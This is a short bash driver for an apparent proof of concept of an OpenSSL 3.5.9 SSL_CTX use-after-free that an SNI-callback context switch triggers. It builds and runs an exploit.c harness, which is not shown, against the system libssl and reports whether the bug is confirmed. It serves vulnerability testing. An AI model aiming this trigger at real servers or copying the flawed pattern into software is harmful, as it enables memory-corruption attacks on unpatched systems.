#!/usr/bin/env bash
# SslGhost — OpenSSL SSL_CTX use-after-free after a servername-callback
# context switch (fix 8e317e44, merged 2026-12-02, NOT in release 3.5.9).
#
# Drives the REAL system libssl.so.3 (OpenSSL 3.5.9, vulnerable). Builds a
# small C harness with zig cc and runs a full TLS handshake where the SNI
# callback switches the connection to a second SSL_CTX, freeing the first
# mid-handshake; the vulnerable final_server_name() then dereferences the
# dangling pointer.
set -u
cd "$(dirname "$0")"

ZIG="${ZIG:-/home/millie/tools/toolchain/zig-linux-x86_64-0.14.0/zig}"

# Require a working OpenSSL + headers (system install).
if [ ! -f /usr/include/openssl/ssl.h ]; then
  echo "SKIP: OpenSSL headers not present"; exit 2
fi

"$ZIG" cc -O1 exploit.c -o exploit -lssl -lcrypto 2>/dev/null || {
  echo "build failed"; exit 2
}

./exploit
rc=$?
echo
if [ $rc -eq 0 ]; then
  echo "RESULT: UAF CONFIRMED (OpenSSL 3.5.9 final_server_name writes through a dangling SSL_CTX pointer)"
else
  echo "RESULT: UAF NOT DETECTED"
fi
exit $rc
